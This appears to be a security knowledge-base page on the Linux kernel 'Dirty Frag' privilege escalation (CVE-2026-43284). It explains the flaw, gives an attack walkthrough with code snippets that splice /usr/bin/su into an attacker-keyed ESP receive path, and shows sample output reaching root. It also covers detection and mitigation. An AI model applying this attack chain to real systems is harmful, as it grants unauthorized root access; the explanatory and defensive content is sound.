# page-cache write Dirty Frag (CVE-2026-43284)

> "Dirty Frag": an in-place ESP decrypt over page-cache-backed fragments lets an unprivileged (namespaced) user write controlled bytes into the page cache of read-only files, pivoting to root.

## Mechanism

!!! note "The invariant: never decrypt in place over pages the kernel does not exclusively own"
    The IPsec ESP input path may decrypt an skb's payload *in place* — XORing the
    AES-GCM keystream straight onto the skb's pages — only when those pages are
    privately owned by the network stack. When the receive skb carries
    externally-owned, page-cache-backed fragments (e.g. file pages spliced in
    from a regular file), ESP is required to copy the data first
    (`skb_cow_data()`) so the cleartext never lands on a page another subsystem
    owns.

    Dirty Frag (CVE-2026-43284) is the failure of that invariant in the esp4 /
    esp6 receive paths: the in-place decryption fast path introduced in 2017
    (commit `cac2661c53f3`, IPsec ESP receive in-place fast path) can run over a
    paged buffer that is still backed by the page cache. Because the attacker
    installs the xfrm state, they choose the ESP key — so the "decryption" is a
    controlled write: `keystream XOR ciphertext = chosen plaintext`. The result
    is a small deterministic STORE primitive (reported as a 4-byte store) into
    the in-memory copy of a read-only file. The on-disk bytes are untouched, but
    the cached page used by `execve()` is modified.

    Unlike Dirty Pipe — which hinges on a narrow race in pipe-buffer flag
    handling — Dirty Frag is a deterministic logic flaw: high success rate, low
    panic risk. CVE-2026-43500 is the paired RxRPC page-cache write, useful to
    obtain the namespace/`CAP_NET_ADMIN` foothold the ESP write needs.

## Walkthrough

!!! warning "Authorized testing only"
    The steps below mirror the public disclosure and vendor FAQs at a conceptual
    level. Run only on systems you own or are authorized to test, ideally a
    disposable VM on an unpatched kernel.

The exploit needs two things: the ability to drive `NETLINK_XFRM` (usually
`CAP_NET_ADMIN`, obtainable inside an unprivileged user+net namespace on default
distro configs), and the ability to push page-cache-backed fragments into the
ESP receive path via `splice()`.

```c
/* CAP_NET_ADMIN inside a fresh netns is enough to install xfrm state */
unshare(CLONE_NEWUSER | CLONE_NEWNET);
```

```bash
# conceptual equivalent of the attacker-chosen ESP SA (known AEAD key)
ip xfrm state add src <a> dst <b> proto esp spi 0x1000 \
    mode transport \
    aead 'rfc4106(gcm(aes))' 0x<known-key> 128
```

```c
/* stage a read-only privileged binary as page-cache-backed frags */
int f = open("/usr/bin/su", O_RDONLY);
splice(f, &off, pipe_w, NULL, len, SPLICE_F_MOVE);
splice(pipe_r, NULL, esp_sock, NULL, len, SPLICE_F_MOVE);
/* ESP input decrypts in place over the shared frags -> page-cache write */
```

??? example "Expected outcome"
    ```text
    $ ls -l /usr/bin/su            # on-disk file unchanged, still root:root 4755
    -rwsr-xr-x 1 root root 71912 ... /usr/bin/su
    $ ./dirtyfrag
    [*] CAP_NET_ADMIN via userns+netns
    [*] ESP SA installed (aes-gcm, known key)
    [*] splicing /usr/bin/su pages into ESP receive path
    [*] in-place decrypt -> controlled store into page cache
    [+] cached image of /usr/bin/su patched
    $ su                            # runs the modified cached image
    # id
    uid=0(root) gid=0(root) ...
    ```
    The on-disk file is never written, so disk-based file-integrity checks pass.

## Detection

- Behavioral telemetry on the syscall chain: `unshare(CLONE_NEWUSER | CLONE_NEWNET)`
  followed by `NETLINK_XFRM` SA-install operations from non-VPN processes.
- `splice()` from a regular file into a socket feeding esp4/esp6 input, in tight loops.
- Page-cache vs. on-disk divergence for privileged binaries: cached pages that
  differ from on-disk contents with no legitimate writer is a strong indicator
  (periodic re-read after `posix_fadvise(POSIX_FADV_DONTNEED)`).

## Mitigation

- **Patch:** apply the kernel fix that forces a copy (`skb_cow_data()`) before ESP
  in-place decryption when the buffer holds externally-owned/page-cache frags.
- **Blacklist ESP / RxRPC modules** if unused:

  ```sh
  printf 'install esp4 /bin/false\ninstall esp6 /bin/false\ninstall rxrpc /bin/false\n' \
      > /etc/modprobe.d/dirtyfrag.conf
  ```

- **Restrict unprivileged namespaces** to remove the `CAP_NET_ADMIN` foothold:

  ```sh
  echo 'user.max_user_namespaces=0' > /etc/sysctl.d/dirtyfrag.conf && sysctl --system
  ```

- **Flush poisoned cache** after suspected compromise: `echo 3 > /proc/sys/vm/drop_caches`.

The page-cache write primitive and pivot-to-root model are shared with the
[Fragnesia page-level UAF write](page-level-uaf-fragnesia.md) and the original
[Dirty Pipe page-cache write](dirty-pipe-pipe-page-cache-write.md).

## References

- [Sysdig — Dirty Frag (CVE-2026-43284 and CVE-2026-43500)](https://www.sysdig.com/blog/dirty-frag-cve-2026-43284-and-cve-2026-43500-detecting-unpatched-local-privilege-escalation-via-linux-kernel-esp-and-rxrpc)
- [Tenable — Dirty Frag (CVE-2026-43284, CVE-2026-43500) FAQ](https://www.tenable.com/blog/dirty-frag-cve-2026-43284-cve-2026-43500-frequently-asked-questions-linux-kernel-lpe)
- [Wiz — Dirty Frag: Linux kernel LPE via ESP and RxRPC](https://www.wiz.io/blog/dirty-frag-linux-kernel-local-privilege-escalation-via-esp-and-rxrpc)
